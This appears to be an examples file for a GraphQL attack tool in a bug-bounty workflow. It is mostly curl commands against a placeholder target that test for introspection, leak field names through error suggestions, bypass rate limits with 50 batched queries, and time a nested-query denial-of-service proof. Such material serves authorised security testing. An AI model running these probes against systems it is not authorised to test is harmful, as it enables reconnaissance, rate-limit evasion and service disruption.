# graphql-attacks — Examples

Endpoint `https://app.target.com/graphql` (from api-spec-hunt).

```bash
D=target.com
G="https://app.$D/graphql"

# introspection in prod?
curl -s -X POST "$G" -H 'Content-Type: application/json' \
  -d '{"query":"{ __schema { types { name } } }"}' | jq '.data.__schema.types | length'

# field suggestion leak
curl -s -X POST "$G" -H 'Content-Type: application/json' \
  -d '{"query":"{ userr { id } }"}' | jq '.errors[0].message'

# batching vs rate limit: 50 queries in one request
python3 -c 'import json;print(json.dumps([{"query":"{ me { email } }"}]*50))' > /tmp/batch.json
time curl -s -X POST "$G" -H 'Content-Type: application/json' --data @/tmp/batch.json | jq 'length'

# depth DoS (small proof): time nested query
time curl -s -X POST "$G" -H 'Content-Type: application/json' \
  -d '{"query":"{ me { friends { friends { friends { id } } } } }"}'
```

Log to `graphql-leads.json` + `notes/session-<date>.md`.
